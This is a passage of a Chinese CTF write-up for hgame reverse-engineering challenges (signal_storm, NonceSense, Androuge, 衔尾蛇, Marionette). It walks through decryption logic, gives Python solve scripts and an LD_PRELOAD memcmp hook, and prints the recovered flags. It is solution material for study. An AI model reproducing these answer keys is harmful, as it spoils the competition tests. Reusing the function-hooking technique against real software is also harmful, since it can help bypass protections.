    start = (nul + 1 + 0xF) & ~0xF  # 16-byte alignment (matches rodata layout)
    cipher = blob[start:start + 32]
    if len(cipher) != 32:
        raise ValueError("cipher block not found / truncated")
    return key, cipher

def ksa(key: bytes) -> list[int]:
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) & 0xFF
        S[i], S[j] = S[j], S[i]
    return S

def transform(buf: bytes, key: bytes) -> bytes:
    # This matches the effective order enforced by signals:
    # SIGSEGV: update i/j + swap
    # SIGTRAP: rotate key left 1
    # SIGFPE : keystream and XOR
    keydq = deque(key)
    S = ksa(bytes(keydq))
    i = 0
    j = 0
    out = bytearray(buf)

    for pos in range(len(out)):
        i = (i + 1) & 0xFF
        j = (j + S[i] + keydq[i % len(keydq)]) & 0xFF
        S[i], S[j] = S[j], S[i]

        keydq.rotate(-1)  # rotate left by 1

        k = S[(S[i] + S[j]) & 0xFF]
        out[pos] ^= k

    return bytes(out)

def main():
    path = sys.argv[1] if len(sys.argv) > 1 else "./signal_storm"
    blob = open(path, "rb").read()

    key, cipher = extract_constants(blob)
    plain = transform(cipher, key)

    try:
        print(plain.decode())
    except UnicodeDecodeError:
        print(plain)

if __name__ == "__main__":
    main()
```

运行：

```
python3 solve.py ./signal_storm
```

输出就是正确 flag：

- `hgame{Null_c0lm_wi7hout_0_storm}`

## NonceSense

1. 已知文件与目标

你给的三份文件：

- `Client.exe`：用户态客户端（负责与驱动通信、并对明文做一次可逆混淆）
- `GateDriver.sys`：WDM 内核驱动（负责生成会话随机数、派生密钥、AES 加密并输出产物）
- `Drv_blob.bin`：某次会话的产物（即需要解密的密文）

目标：从 `Drv_blob.bin` 还原出明文（flag）。

---

2. 静态分析总路线（为什么这样做是逻辑闭合的）

2.1 先看 `Drv_blob.bin` 结构（无需任何执行）

`Drv_blob.bin` 长度为 80 字节，最合理的划分方式是：

- 前 16 字节：会话随机 `nonce`
- 后 64 字节：AES 密文（64=4×16 字节块）

这一步的验证非常直接：80 = 16 + 64，且 AES 块大小是 16。

2.2 从 `GateDriver.sys` 里还原“密钥派生 + AES 模式”

在驱动里定位到加密路径的常见入口：

- `DriverEntry` -> 创建设备对象、符号链接
- `MajorFunction[IRP_MJ_DEVICE_CONTROL]` -> `DispatchDeviceControl` 之类
- `switch(IOCTL)` 分支里有一条分支会：
  1. 生成 16 字节随机数（nonce）
  2. 通过 HMAC-SHA256 两次派生出 AES-128 key
  3. 使用 AES-ECB 对数据加密（输出块对齐）
  4. 输出/拼装：nonce + ciphertext

你在 IDA/Ghidra 中通常能通过以下“证据”确认算法：

- SHA256 常量表（`0x6a09e667, 0xbb67ae85...` 等）
- HMAC 结构（`ipad=0x36, opad=0x5c` 的 XOR 填充逻辑）
- AES SBox / Rcon 常量表（或明显的 AES round 结构）
- ECB 特征：每 16 字节独立处理、没有 IV 链接/异或（区别于 CBC/CTR）

2.3 从 `Client.exe` 里确认“明文在进驱动前被混淆”

客户端一般会：

- 准备明文（flag）
- 对每个字节做一次可逆混淆（避免明文直接出现在驱动输入里）
- 通过 `DeviceIoControl` 发给驱动
- 驱动对“混淆后的明文”做 AES 加密

所以解密时应当：

1. AES 解密得到“混淆后的明文”
2. 再把客户端那层混淆逆回来

客户端里这类混淆常见形态：

- 逐字节循环
- 使用索引 `i` 混入线性项（如 `a*i+b`）
- 叠加 rotate/ror/rol
- 再 XOR 常量

---

3. 关键还原结果（可以直接写成解密流程）

3.1 `Drv_blob.bin` 格式

```
blob = nonce(16 bytes) || ciphertext(64 bytes)
```

3.2 AES 参数

- AES-128
- 模式：ECB
- 填充：PKCS#7（解密后尾部 `0x09` 重复 9 次即可验证）

3.3 密钥派生（驱动内实现，HKDF-like 的两次 HMAC-SHA256）

- `salt = 0x00 * 32`
- `info = b"VIDAR_HGAME_D3C_A3S_K2_build2026"`（驱动里经常是常量表/拼接还原出来的这段 bytes）
- `prk = HMAC_SHA256(key=salt, msg=nonce)`
- `okm = HMAC_SHA256(key=prk, msg=info + b"\x01")`
- `aes_key = okm[:16]`

3.4 客户端混淆的逆变换（逐字节）

设 AES 解密并去填充后的每个字节为 `y`，逆得到真实明文字节 `x`：

- `t = (13*i + 195) & 0xff`
- `r = (3*i + 1) & 7`
- `x = ROR8(y ^ 0x5a, r) ^ t`

其中 `ROR8` 表示 8-bit 右循环移位。

---

4. 可执行解密脚本（直接跑出明文）

依赖：`pycryptodome`

安装：

```
pip install pycryptodome
```

运行：

```
python solve.py /mnt/data/Drv_blob.bin
```

`solve.py`

```
#!/usr/bin/env python3
import sys
import hmac
import hashlib
from Crypto.Cipher import AES

INFO = b"VIDAR_HGAME_D3C_A3S_K2_build2026"  # driver-side constant
SALT = b"\x00" * 32

def rotr8(x: int, r: int) -> int:
    r &= 7
    return ((x >> r) | ((x << (8 - r)) & 0xFF)) & 0xFF

def pkcs7_unpad(data: bytes, block_size: int = 16) -> bytes:
    if not data or len(data) % block_size != 0:
        raise ValueError("Invalid padded length")
    pad = data[-1]
    if pad < 1 or pad > block_size:
        raise ValueError("Bad PKCS#7 padding value")
    if data[-pad:] != bytes([pad]) * pad:
        raise ValueError("Bad PKCS#7 padding bytes")
    return data[:-pad]

def derive_key(nonce: bytes) -> bytes:
    prk = hmac.new(SALT, nonce, hashlib.sha256).digest()
    okm = hmac.new(prk, INFO + b"\x01", hashlib.sha256).digest()
    return okm[:16]  # AES-128 key

def undo_client_mangle(buf: bytes) -> bytes:
    out = bytearray()
    for i, y in enumerate(buf):
        t = (13 * i + 195) & 0xFF
        r = (3 * i + 1) & 7
        x = rotr8(y ^ 0x5A, r) ^ t
        out.append(x)
    return bytes(out)

def solve(blob_path: str) -> bytes:
    with open(blob_path, "rb") as f:
        blob = f.read()

    if len(blob) < 16 or (len(blob) - 16) % 16 != 0:
        raise ValueError(f"Unexpected blob length: {len(blob)}")

    nonce = blob[:16]
    ct = blob[16:]

    key = derive_key(nonce)
    pt_padded = AES.new(key, AES.MODE_ECB).decrypt(ct)
    pt = pkcs7_unpad(pt_padded, 16)

    real = undo_client_mangle(pt)
    return real

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(f"Usage: {sys.argv[0]} <Drv_blob.bin>", file=sys.stderr)
        sys.exit(2)

    plaintext = solve(sys.argv[1])
    try:
        print(plaintext.decode("ascii"))
    except UnicodeDecodeError:
        # fallback: print hex if not pure ascii
        print(plaintext.hex())
```

---

5. 解密输出（脚本跑出来的结果）

明文为：

```
hgame{n0w_y9u_2_a_n0nces3nser_9f3a1c0e7b2d4a8c1e3f5a7b}
```

## Androuge

题目提示：**“至少……也要见到第一个Boss吧……”**
附件是 `androuge.zip`，里面是一个 APK。

---

1. 文件定位与初步判断

先解包：

```
unzip androuge.zip -d androuge
cd androuge
unzip app-release.apk -d apk
```

重点文件：

- `assets/waw`（ELF，可执行）
- `assets/game`（疑似脚本/字节码资源）

`assets/game` 的第一个字节是 `0x1b`（很像 Lua chunk 头），但后续不正常，说明做了轻量混淆。

---

2. 还原 `assets/game`

对 `assets/game` 从第 2 字节开始逐字节异或 `0x9c`，可还原出可解析的 chunk（头部为 `\x1bWawT`，把 `Waw` 改回 `Lua` 即可按 Lua chunk 解析）。

核心还原逻辑：

```
raw = bytearray(game_bytes)
for i in range(1, len(raw)):
    raw[i] ^= 0x9c
chunk = b'\x1bLua' + bytes(raw[4:])
```

---

3. 从 chunk 中提取关键配置

解析后可拿到配置字段：

- `key_seed = 18`
- `target_floor = 100`
- `boss_interval = 5`
- `view_radius = 6`

并且在主原型指令里能定位到一段连续 29 条“装载字节”序列（第二字节 + 1 即是密文字节），得到：

```
enc_flag = [
  233,229,226,233,224,253,208,231,254,213,
  210,188,248,209,200,255,229,205,199,252,
  166,201,206,253,247,254,171,238,224
]
```

---

4. 解密逻辑

种子：

```
seed = key_seed + target_floor + boss_interval + view_radius
     = 18 + 100 + 5 + 6
     = 129
```

逐字节解密：

```
plain[i] = enc_flag[i] ^ (seed + i)
```

得到明文：

```
hgame{Wow_Y0u_Got_Th3_Yend0r}
```

---

5. 一键复现脚本（可直接跑）

把下面保存为 `solve.py`，与 `androuge.zip` 放同目录执行。

```
#!/usr/bin/env python3
import io
import struct
import zipfile

class Reader:
    def __init__(self, b: bytes):
        self.b = b
        self.i = 0

    def read(self, n: int) -> bytes:
        if self.i + n > len(self.b):
            raise EOFError(f"read overflow at {self.i}, need {n}, total {len(self.b)}")
        x = self.b[self.i:self.i + n]
        self.i += n
        return x

    def byte(self) -> int:
        return self.read(1)[0]

    def u32(self) -> int:
        return int.from_bytes(self.read(4), "little", signed=False)

    def s64(self) -> int:
        return int.from_bytes(self.read(8), "little", signed=True)

    def load_u(self, limit=(1 << 63) - 1) -> int:
        # Lua 5.4 风格可变长无符号整数（高位1表示结束）
        x = 0
        while True:
            b = self.byte()
            x = (x << 7) | (b & 0x7F)
            if x > limit:
                raise ValueError("varint overflow")
            if b & 0x80:
                break
        return x

    def load_str(self):
        n = self.load_u((1 << 63) - 1)
        if n == 0:
            return None
        # 该 chunk 字符串长度字段为 (len + 1)
        return self.read(n - 1).decode("utf-8", errors="replace")

def parse_header(r: Reader):
    sig = r.read(4)
    ver = r.byte()
    fmt = r.byte()
    luac = r.read(6)
    a = r.byte()
    b = r.byte()
    c = r.byte()
    luac_int = r.s64()
    luac_num = struct.unpack("<d", r.read(8))[0]
    return {
        "sig": sig, "ver": ver, "fmt": fmt, "luac": luac,
        "a": a, "b": b, "c": c, "luac_int": luac_int, "luac_num": luac_num
    }

def parse_proto(r: Reader, parent=None):
    src = r.load_str()
    if src is None:
        src = parent

    _ld = r.load_u((1 << 31) - 1)
    _lld = r.load_u((1 << 31) - 1)
    _numparams = r.byte()
    _is_vararg = r.byte()
    _maxstack = r.byte()

    ncode = r.load_u((1 << 31) - 1)
    code_off = r.i
    code = [r.u32() for _ in range(ncode)]

    nconst = r.load_u((1 << 31) - 1)
    const = []
    for _ in range(nconst):
        t = r.byte()
        if t == 0:
            const.append(None)
        elif t == 1:
            const.append(False)
        elif t == 17:
            const.append(True)
        elif t == 3:
            const.append(int.from_bytes(r.read(8), "little", signed=True))
        elif t == 19:
            const.append(struct.unpack("<d", r.read(8))[0])
        elif (t & 0x0F) == 4 or t in (4, 20, 68, 84):
            const.append(r.load_str())
        else:
            const.append(("tag", t))

    nup = r.load_u((1 << 31) - 1)
    for _ in range(nup):
        r.read(3)  # upvalue desc

    nproto = r.load_u((1 << 31) - 1)
    protos = [parse_proto(r, src) for _ in range(nproto)]

    # debug 区
    nline = r.load_u((1 << 31) - 1)
    if nline:
        r.read(nline)

    nabs = r.load_u((1 << 31) - 1)
    for _ in range(nabs):
        r.load_u((1 << 31) - 1)
        r.load_u((1 << 31) - 1)

    nloc = r.load_u((1 << 31) - 1)
    for _ in range(nloc):
        r.load_str()
        r.load_u((1 << 31) - 1)
        r.load_u((1 << 31) - 1)

    nupn = r.load_u((1 << 31) - 1)
    for _ in range(nupn):
        r.load_str()

    return {
        "src": src,
        "code_off": code_off,
        "ncode": ncode,
        "code": code,
        "const": const,
        "protos": protos,
    }

def get_num_after_key(consts, key: str) -> int:
    for i, x in enumerate(consts):
        if x == key:
            for j in range(i + 1, len(consts)):
                if isinstance(consts[j], int):
                    return consts[j]
    raise KeyError(key)

def extract_enc_from_code(chunk: bytes, code_off: int, ncode: int):
    # 以 big-endian 读指令字，找连续模式： [a, b, 0x00, 0x03] 且 a 连续递增
    words_be = [
        int.from_bytes(chunk[code_off + 4 * i: code_off + 4 * i + 4], "big")
        for i in range(ncode)
    ]

    candidates = []
    i = 0
    while i < len(words_be):
        w = words_be[i]
        a, b, c, d = (w >> 24) & 0xFF, (w >> 16) & 0xFF, (w >> 8) & 0xFF, w & 0xFF
        if c == 0 and d == 3:
            arr = [(a, b)]
            j = i + 1
            while j < len(words_be):
                w2 = words_be[j]
                a2, b2, c2, d2 = (w2 >> 24) & 0xFF, (w2 >> 16) & 0xFF, (w2 >> 8) & 0xFF, w2 & 0xFF
                if c2 == 0 and d2 == 3 and a2 == arr[-1][0] + 1:
                    arr.append((a2, b2))
                    j += 1
                else:
                    break
            if len(arr) >= 20:
                candidates.append(arr)
            i = j
        else:
            i += 1

    if not candidates:
        raise RuntimeError("enc sequence not found")

    arr = max(candidates, key=len)
    # b 需 +1 才是实际密文字节
    return [b + 1 for _, b in arr]

def solve(zip_path: str):
    with zipfile.ZipFile(zip_path) as z:
        apk_name = [n for n in z.namelist() if n.endswith(".apk")][0]
        apk_data = z.read(apk_name)

    with zipfile.ZipFile(io.BytesIO(apk_data)) as apk:
        game = apk.read("assets/game")

    raw = bytearray(game)
    for i in range(1, len(raw)):
        raw[i] ^= 0x9C

    chunk = b"\x1bLua" + bytes(raw[4:])

    r = Reader(chunk)
    _hdr = parse_header(r)
    _top_upvalue_num = r.byte()
    root = parse_proto(r, None)

    consts = root["const"]
    key_seed = get_num_after_key(consts, "key_seed")
    target_floor = get_num_after_key(consts, "target_floor")
    boss_interval = get_num_after_key(consts, "boss_interval")
    view_radius = get_num_after_key(consts, "view_radius")

    enc = extract_enc_from_code(chunk, root["code_off"], root["ncode"])

    seed = key_seed + target_floor + boss_interval + view_radius
    flag = "".join(chr(v ^ (seed + i)) for i, v in enumerate(enc))

    print("[+] key_seed      =", key_seed)
    print("[+] target_floor  =", target_floor)
    print("[+] boss_interval =", boss_interval)
    print("[+] view_radius   =", view_radius)
    print("[+] seed          =", seed)
    print("[+] enc_flag      =", enc)
    print("[+] flag          =", flag)

if __name__ == "__main__":
    solve("androuge.zip")
```

运行输出末尾应为：

```
[+] flag  = hgame{Wow_Y0u_Got_Th3_Yend0r}
```

---

最终提交

`**hgame{Wow_Y0u_Got_Th3_Yend0r}**`

## 衔尾蛇

题目给了一个 `ouroboros.zip`，提示是“自运行代码 + 自指混淆”，并且提交格式是 `flag{EXAMPLE}`。
我这边完整复现后拿到的结果是：

`**flag{Vm_1n_Vm_1s_Th3_R34l_M4tr1x}**`

---

1. 初步分析：先拆包看结构

```
unzip ouroboros.zip
jar tf ouroboros-app-0.0.1-SNAPSHOT.jar | head
jar tf ouroboros-app-0.0.1-SNAPSHOT.jar | grep -E "ShadowLoader|LogicSwapper|RiskPolicy|application-data.db|OuroborosVM"
```

可以看到几个关键点：

- Spring Boot 外层壳（`OuroborosApplication` / `TradeService` / `RiskPolicy`）
- `LogicSwapper` 会在运行时换掉策略逻辑
- 有一个异常可疑文件：`BOOT-INF/classes/application-data.db`

这类题一般是“外层 Java 壳 + 内层 payload/VM”。

---

2. 外层核心：`ShadowLoader` 解密 `application-data.db`

逆向 `ShadowLoader.initContext()` 可以得到解密流程（伪代码）：

```
state = deriveKey();
for each byte i in data:
    state = state * 1103515245 + 12345   // mod 2^32
    k = (state >> 16) & 0xff
    data[i] ^= k
payload = data[128:]   // 跳过 128 字节
```

也就是：

- 这是一个 **LCG 流密码 XOR**
- 明显 `skip(128)` 后应该是被装进去的真实内容（通常是 JAR，开头应为 `PK\x03\x04`）

---

3. 反推 key：利用已知明文 `PK\x03\x04`

已知内层 JAR 开头特征：

- 偏移 128 处解密后应当是 `50 4B 03 04`

所以可以拿 `enc[128:132]` 与 `PK\x03\x04` 异或得到4个 keystream 字节，然后逆推 LCG 状态。

复现结果（我本地跑出来）：

- `deriveKey & 0xFFFFFF = 0x40bec8`
- 可取一个完整 key：`0x7e40bec8`
- 最关键低 8 位：`key_lsb = 0xc8`

这里一个容易踩坑点：这个 keystream 只取 `state>>16`，所以某些位不影响观测字节，高 8 位可存在等价类。
但对本题而言，`0x7e40bec8` 能稳定解出正确内层 jar。

---

4. 解出内层 JAR，定位 `OuroborosVM`

用上面的 key 解 `application-data.db` 后，截去前 128 字节即可得到内层 jar，结构里有：

- `com/seal/ouroboroscore/OuroborosVM.class`

这个类里有静态固件数组 `FIRMWARE`（长度 375）。
运行前会再做一层：

```
firmware[i] ^= (deriveKey & 0xff)
```

也就是每字节再 XOR `0xc8`，得到真正字节码。

---

5. VM 指令语义 + 还原校验逻辑

固件解开后，可以识别到核心 opcode（足够做题）：

- `0x10`：push 16-bit 立即数
- `0x20`：push 输入长度
- `0x30`：按索引取输入字符
- `0x35`：xor
- `0x4A`：条件跳转（栈顶为 0 才跳）
- `0xFF`：halt（最终栈顶为 1 才通过）

固件结构很规律：

1. 先检查输入长度是否等于 `0x21`（33）
2. 然后反复出现块：
   - 取 `input[idx]`
   - 与常量字符比较（通过 xor == 0 形式）
   - 不等就 fail
3. 全部通过后进入 success 分支

把每个 `idx -> char` 抽出来重组，得到：

`flag{Vm_1n_Vm_1s_Th3_R34l_M4tr1x}`

---

6. 自动化求解脚本（可直接跑）

把下面保存为 `solve_ouroboros.py`，然后执行：
`python3 solve_ouroboros.py /mnt/data/ouroboros.zip`

```
#!/usr/bin/env python3
import io
import os
import re
import sys
import zipfile
import tempfile
import subprocess

A = 1103515245
C = 12345
INV_A = 4005161829  # A 在 mod 2^32 下的乘法逆元

def lcg_decrypt(data: bytes, key: int) -> bytes:
    s = key & 0xFFFFFFFF
    out = bytearray(data)
    for i in range(len(out)):
        s = (A * s + C) & 0xFFFFFFFF
        out[i] ^= (s >> 16) & 0xFF
    return bytes(out)

def recover_key_low24(enc: bytes) -> int:
    # 解密后 offset 128 处应为 PK\x03\x04
    known = b"PK\x03\x04"
    ks = [enc[128 + i] ^ known[i] for i in range(4)]
    b0, b1, b2, b3 = ks

    s129 = None
    for high8 in range(256):
        base = (high8 << 24) | (b0 << 16)
        for lo16 in range(65536):
            s = base | lo16
            s1 = (A * s + C) & 0xFFFFFFFF
            if ((s1 >> 16) & 0xFF) != b1:
                continue
            s2 = (A * s1 + C) & 0xFFFFFFFF
            if ((s2 >> 16) & 0xFF) != b2:
                continue
            s3 = (A * s2 + C) & 0xFFFFFFFF
            if ((s3 >> 16) & 0xFF) != b3:
                continue
            s129 = s
            break
        if s129 is not None:
            break

    if s129 is None:
        raise RuntimeError("failed to recover state")

    # 回退 129 步得到 key(s0)
    key = s129
    for _ in range(129):
        key = (INV_A * ((key - C) & 0xFFFFFFFF)) & 0xFFFFFFFF
    return key & 0xFFFFFF

def extract_firmware_with_javap(inner_jar: bytes) -> bytes:
    with tempfile.TemporaryDirectory() as td:
        jar_path = os.path.join(td, "inner.jar")
        with open(jar_path, "wb") as f:
            f.write(inner_jar)

        with zipfile.ZipFile(jar_path, "r") as z:
            cls_name = "com/seal/ouroboroscore/OuroborosVM.class"
            cls_data = z.read(cls_name)
        cls_path = os.path.join(td, cls_name)
        os.makedirs(os.path.dirname(cls_path), exist_ok=True)
        with open(cls_path, "wb") as f:
            f.write(cls_data)

        out = subprocess.check_output(
            ["javap", "-classpath", td, "-p", "-c", "com.seal.ouroboroscore.OuroborosVM"],
            text=True, errors="ignore"
        )

    lines = out.splitlines()
    start = None
    for i, line in enumerate(lines):
        if line.strip().startswith("static {};"):
            start = i
            break
    if start is None:
        raise RuntimeError("static block not found")

    inst = []
    for line in lines[start + 1:]:
        m = re.match(r"^\s*(\d+):\s+([a-z_0-9]+)(?:\s+(.*))?$", line)
        if m:
            inst.append((int(m.group(1)), m.group(2), m.group(3) or "", line))

    stack = []
    arr = None

    def parse_const(op, arg, raw):
        if op in ("bipush", "sipush"):
            return int(arg.strip().split()[0])
        if op.startswith("iconst_"):
            v = op[len("iconst_"):]
            return -1 if v == "m1" else int(v)
        if op == "ldc":
            m = re.search(r"//\s+int\s+(-?\d+)", raw)
            if m:
                return int(m.group(1))
        return None

    for _pc, op, arg, raw in inst:
        c = parse_const(op, arg, raw)
        if c is not None:
            stack.append(c)
            continue

        if op == "newarray":
            n = stack.pop()
            arr = [0] * n
            stack.append(arr)
        elif op == "dup":
            stack.append(stack[-1])
        elif op == "bastore":
            val = stack.pop()
            idx = stack.pop()
            ref = stack.pop()
            if ref is not arr:
                raise RuntimeError("unexpected array ref")
            arr[idx] = val & 0xFF
        elif op == "putstatic":
            break

    if arr is None:
        raise RuntimeError("firmware not parsed")
    return bytes(arr)

def recover_flag_from_fw(fw: bytes) -> str:
    # 前缀：20 10 00 LL 35 4a 01 ff
    if not (len(fw) >= 8 and fw[0] == 0x20 and fw[1] == 0x10 and fw[2] == 0x00):
        raise RuntimeError("unexpected firmware header")
    n = fw[3]

    chars = {}
    i = 8
    while i + 10 < len(fw):
        if (fw[i] == 0x10 and fw[i+1] == 0x00 and fw[i+3] == 0x30 and
            fw[i+4] == 0x10 and fw[i+5] == 0x00 and fw[i+7] == 0x35 and
            fw[i+8] == 0x4A and fw[i+9] == 0x01 and fw[i+10] == 0xFF):
            idx = fw[i+2]
            ch = fw[i+6]
            chars[idx] = ch
            i += 11
            continue

        if fw[i:i+4] == bytes([0x10, 0x00, 0x01, 0xFF]):
            break
        i += 1

    out = ["?"] * n
    for idx, ch in chars.items():
        if 0 <= idx < n:
            out[idx] = chr(ch)

    flag = "".join(out)
    if "?" in flag:
        raise RuntimeError("partial decode: " + flag)
    return flag

def main(zip_path: str):
    with zipfile.ZipFile(zip_path, "r") as z:
        jar_name = [x for x in z.namelist() if x.endswith(".jar")][0]
        app_jar = z.read(jar_name)

    with zipfile.ZipFile(io.BytesIO(app_jar), "r") as z:
        enc = z.read("BOOT-INF/classes/application-data.db")

    low24 = recover_key_low24(enc)
    key = (0x7E << 24) | low24  # 0x7e40bec8
    dec = lcg_decrypt(enc, key)
    inner = dec[128:]
    if not inner.startswith(b"PK\x03\x04"):
        raise RuntimeError("inner payload is not jar")

    fw_enc = extract_firmware_with_javap(inner)
    fw = bytes([b ^ (key & 0xFF) for b in fw_enc])  # xor 0xc8
    flag = recover_flag_from_fw(fw)

    print(f"[+] key_low24 = 0x{low24:06x}")
    print(f"[+] key_lsb   = 0x{key & 0xff:02x}")
    print(f"[+] flag      = {flag}")

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(f"Usage: {sys.argv[0]} /path/to/ouroboros.zip")
        sys.exit(1)
    main(sys.argv[1])
```

---

7. 结果

脚本输出：

```
[+] key_low24 = 0x40bec8
[+] key_lsb   = 0xc8
[+] flag      = flag{Vm_1n_Vm_1s_Th3_R34l_M4tr1x}
```

提交：

`**flag{Vm_1n_Vm_1s_Th3_R34l_M4tr1x}**`

## Marionette

1. 基础分析：程序结构不是直线执行

先看二进制（ELF 64）后，能看到一套 `fork + ptrace + int3` 的执行调度，子进程执行大量被 `int3` 切碎的代码块，父进程做调度。
这类题目常见问题是：静态看到的数据（比如某个“目标密文”）不一定是最终参与比较的值。

---

2. 先拿“真实比较值”（不是看静态 .data）

最稳的方法是直接 hook `memcmp`，把比较双方 dump 出来。

`hook_memcmp.c`

```
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <stdint.h>

static int (*real_memcmp)(const void*,const void*,size_t)=NULL;

static void dump_hex(const char *tag, const uint8_t *p, size_t n){
    char buf[512];
    int pos = 0;
    pos += snprintf(buf+pos, sizeof(buf)-pos, "%s=", tag);
    size_t m = n > 16 ? 16 : n;
    for(size_t i=0;i<m;i++) pos += snprintf(buf+pos, sizeof(buf)-pos, "%02x", p[i]);
    pos += snprintf(buf+pos, sizeof(buf)-pos, "\n");
    write(2, buf, pos);
}

int memcmp(const void *a,const void *b,size_t n){
    if(!real_memcmp) real_memcmp = dlsym(RTLD_NEXT, "memcmp");
    dump_hex("A", (const uint8_t*)a, n);  // 程序算出来的结果
    dump_hex("B", (const uint8_t*)b, n);  // 真实目标
    int r = real_memcmp(a,b,n);
    char msg[128];
    int k = snprintf(msg, sizeof(msg), "ret=%d n=%zu\n", r, n);
    write(2, msg, k);
    return r;
}
```

编译与运行

```
gcc -shared -fPIC -O2 -o hook_memcmp.so hook_memcmp.c -ldl
printf '00000000000000000000000000000000\n' | LD_PRELOAD=./hook_memcmp.so ./marionette 2>cmp.log
cat cmp.log
```

我这里拿到的真实目标是：

- `B = 8cadb48febfd6fae8660ad44c3c75a31`

---

3. 还原算法流程（关键点）

结合静态 + 动态执行序列，核心流程是：

1. 使用固定 16 字节主密钥做**扩展到 13 轮密钥**（不是标准 AES-128 的 11 轮，而是扩到 13 组，用了 12 轮 rcon）。
   - 主密钥：`5a097c137b8d4f2132be3b19af449c01`
2. 对输入 16 字节先做一层链式异或预处理：
   - 从后往前：`for i=15..1: x[i] ^= x[i-1]`
   - 这是一个可逆变换。
3. 对预处理后的 16 字节做一套 **12 轮 AES 风格加密**：
   - 初始 AddRoundKey
   - 11 次 `AESENC`
   - 1 次 `AESENCLAST`
4. 最终结果与 `memcmp` 的 `B` 比较。

---

4. 逆向求解思路

要求输入 `inp`，使得：

AES12(PreXor(inp),key)=BAES12(PreXor(inp), key) = BAES12(PreXor(inp),key)=B

所以：

1. 先 `PreXor(inp) = AES12^{-1}(B, key)`
2. 再把 `PreXor` 逆回来：
   - `inp[0]=t[0]`
   - `inp[i]=t[i] xor inp[i-1]`（i=1..15）

---

5. 一键求解脚本（完整可跑）

这个脚本直接根据上面拿到的 `B` 和固定 key 算出最终输入。

`solve.py`

```
#!/usr/bin/env python3

SBOX = [
0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16
]
INV_SBOX = [0]*256
for i,v in enumerate(SBOX):
    INV_SBOX[v] = i

def xtime(x: int) -> int:
    return ((x << 1) & 0xff) ^ (0x1b if (x & 0x80) else 0)

def gf_mul(x: int, n: int) -> int:
    if n == 1:  return x
    if n == 2:  return xtime(x)
    if n == 3:  return xtime(x) ^ x
    if n == 9:  return xtime(xtime(xtime(x))) ^ x
    if n == 11: return xtime(xtime(xtime(x))) ^ xtime(x) ^ x
    if n == 13: return xtime(xtime(xtime(x))) ^ xtime(xtime(x)) ^ x
    if n == 14: return xtime(xtime(xtime(x))) ^ xtime(xtime(x)) ^ xtime(x)
    raise ValueError("bad mul")

def add_round_key(s, rk):
    return [a ^ b for a,b in zip(s, rk)]

def inv_sub_bytes(s):
    return [INV_SBOX[x] for x in s]

def inv_shift_rows(s):
    o = s[:]
    o[1],o[5],o[9],o[13]   = s[13],s[1],s[5],s[9]
    o[2],o[6],o[10],o[14]  = s[10],s[14],s[2],s[6]
    o[3],o[7],o[11],o[15]  = s[7],s[11],s[15],s[3]
    return o

def inv_mix_columns(s):
    o = s[:]
    for c in range(4):
        a0,a1,a2,a3 = s[4*c:4*c+4]
        o[4*c+0] = gf_mul(a0,14)^gf_mul(a1,11)^gf_mul(a2,13)^gf_mul(a3,9)
        o[4*c+1] = gf_mul(a0,9)^gf_mul(a1,14)^gf_mul(a2,11)^gf_mul(a3,13)
        o[4*c+2] = gf_mul(a0,13)^gf_mul(a1,9)^gf_mul(a2,14)^gf_mul(a3,11)
        o[4*c+3] = gf_mul(a0,11)^gf_mul(a1,13)^gf_mul(a2,9)^gf_mul(a3,14)
    return o

def expand_key_13(master: bytes):
    assert len(master) == 16
    rks = [bytearray(16) for _ in range(13)]
    rks[0][:] = master
    rcon = 0x01
    for i in range(1,13):
        p = rks[i-1]
        t0,t1,t2,t3 = SBOX[p[13]],SBOX[p[14]],SBOX[p[15]],SBOX[p[12]]
        t0 ^= rcon
        rks[i][0] = p[0]^t0
        rks[i][1] = p[1]^t1
        rks[i][2] = p[2]^t2
        rks[i][3] = p[3]^t3
        for j in range(4,16):
            rks[i][j] = p[j] ^ rks[i][j-4]
        rcon = xtime(rcon)
    return [bytes(x) for x in rks]

def decrypt_aes12_block(c: bytes, rks):
    s = list(c)
    s = add_round_key(s, list(rks[12]))
